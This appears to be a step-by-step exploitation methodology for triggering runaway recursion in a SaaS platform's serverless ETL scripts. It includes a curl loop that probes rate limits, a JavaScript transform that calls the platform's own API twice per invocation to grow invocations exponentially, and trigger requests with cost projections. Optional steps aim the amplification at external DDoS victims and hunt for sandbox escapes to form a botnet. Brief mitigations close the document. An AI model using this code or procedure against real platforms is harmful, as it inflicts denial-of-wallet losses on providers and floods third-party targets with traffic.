# Recursive Amplification via Serverless ETL Pipeline (Denial-of-Wallet / DDoS)

## Overview

SaaS data platforms supporting user-defined ETL transformation scripts in serverless environments may allow those scripts to issue outbound HTTP requests back to the platform's own public source API. Without real-time rate limiting, recursion detection, or self-reference prevention, single trigger request can produce exponential amplification — 10 million+ invocations under two minutes. Constitutes both Denial-of-Wallet attack against platform and, if ETL script includes outbound requests to third-party target, on-demand distributed DDoS.

## Indicators of Vulnerability

- Platform exposes public-facing source/ingest API that ETL scripts can authenticate against using same API key user holds
- Custom ETL scripts can make arbitrary outbound HTTP requests
- Rate limits enforced on monthly/billing-period basis, not in real-time per API key
- Serverless runtime triggered via API Gateway (not SNS/SQS/Lambda-to-Lambda) — AWS Lambda's built-in recursion detection **does not fire** for API Gateway invocations
- Free-tier sign-up available without billing info → zero-cost attack initiation
- Platform event count dashboard shows rapid growth after single trigger (50K → 250K events within seconds)

## Exploitation Methodology

1. **Register free-tier account.** Confirm no billing information required.

2. **Identify ETL scripting interface.** Locate feature allowing custom JavaScript transformation functions. Confirm outbound `fetch`/HTTP calls permitted within script sandbox.

3. **Determine self-referencing path.** Single test request to `api.target.example.com/v1/source` with valid Bearer token confirms 200 response — establishes feedback loop.

4. **Probe real-time rate limiting.**

   ```bash
   for i in $(seq 1 100); do
     curl -s -o /dev/null -w "%{http_code}\n" \
       -X POST "https://api.target.example.com/v1/source" \
       -H "Authorization: Bearer $API_KEY" \
       -d '{"test": true}' &
   done
   wait
   # No 429 responses = real-time enforcement absent
   ```

5. **Deploy recursive ETL script.** N=2 per invocation produces exponential growth:

   ```javascript
   async function transform(event) {
     const apiKey = "YOUR_API_KEY";
     const endpoint = "https://api.target.example.com/v1/source";

     await fetch(endpoint, {
       method: "POST",
       headers: { "Authorization": `Bearer ${apiKey}` },
       body: JSON.stringify(event)
     });

     await fetch(endpoint, {
       method: "POST",
       headers: { "Authorization": `Bearer ${apiKey}` },
       body: JSON.stringify(event)
     });

     return event;
   }
   ```

6. **Fire initial trigger.** Single POST to source API starts loop. Observe event statistics dashboard — exponential growth confirms recursion active.

7. **(Optional) Weaponize for external DDoS.** Add outbound request to arbitrary external target within ETL script. Every recursive invocation sends request to `target.example.com` from cloud provider's distributed IPs — IP-based blocking ineffective.

8. **(Optional) Enumerate sandbox for escape.** List packages in ETL sandbox. Identify outdated libraries with known code injection CVEs. Successful escape enables raw TCP/UDP/ICMP, converting amplified pool into full botnet.

## Example Requests and Responses

### Trigger request

```http
POST /v1/source HTTP/1.1
Host: api.target.example.com
Authorization: Bearer <attacker_api_key>
Content-Type: application/json

{"test": true}
```

```http
HTTP/1.1 200 OK
Content-Type: application/json

{"received": true, "eventId": "evt_abc123"}
```

### Rate limit probe — confirms absence of real-time enforcement

```http
POST /v1/source HTTP/1.1
Host: api.target.example.com
Authorization: Bearer <attacker_api_key>
Content-Type: application/json
X-Request-Id: burst-test-<n>

{"test": true}
```

**Vulnerable:** `HTTP/1.1 200 OK` across all 100 concurrent requests.

**Mitigated:** `HTTP/1.1 429 Too Many Requests`

## Validation and Impact Demonstration

### CONFIRM

Send single ETL script invocation calling back to source API once (N=1). Confirm dashboard shows exactly 2 total events (original + recursive). Proves feedback path without triggering amplification.

### EXPLOIT

Set N=2 in ETL script. Fire single trigger. Capture event count at 30 seconds:

```
t=0s:    1 event
t=5s:    ~32 events      (2^5)
t=15s:   ~32,768 events  (2^15)
t=30s:   ~1,000,000+     (2^20)
t=120s:  10,000,000+     (Denial-of-Wallet threshold)
```

### POC

```
Assumption: platform bills $0.0001 per ETL invocation
10,000,000 invocations × $0.0001 = $1,000 in ~2 minutes from free-tier account

For external DDoS: 10M+ invocations → ~83,000 requests/second to victim from distributed cloud IPs
```

## Key Takeaways

- AWS Lambda recursion detection scoped to SNS/SQS/Lambda-to-Lambda only; API Gateway entry points receive no built-in protection.
- Monthly quota enforcement is not substitute for real-time rate limiting — attacker can exhaust year's quota in two minutes.
- Denial-of-Wallet is asymmetric: attacker pays nothing (free tier); platform incurs full serverless compute cost.
- User-controlled code execution + scalable serverless = high-risk combination.
- Mitigations: real-time per-key rate limits; explicit blocking of self-referencing calls; recursion depth tracking via propagated request headers (e.g., `X-Recursion-Depth`).
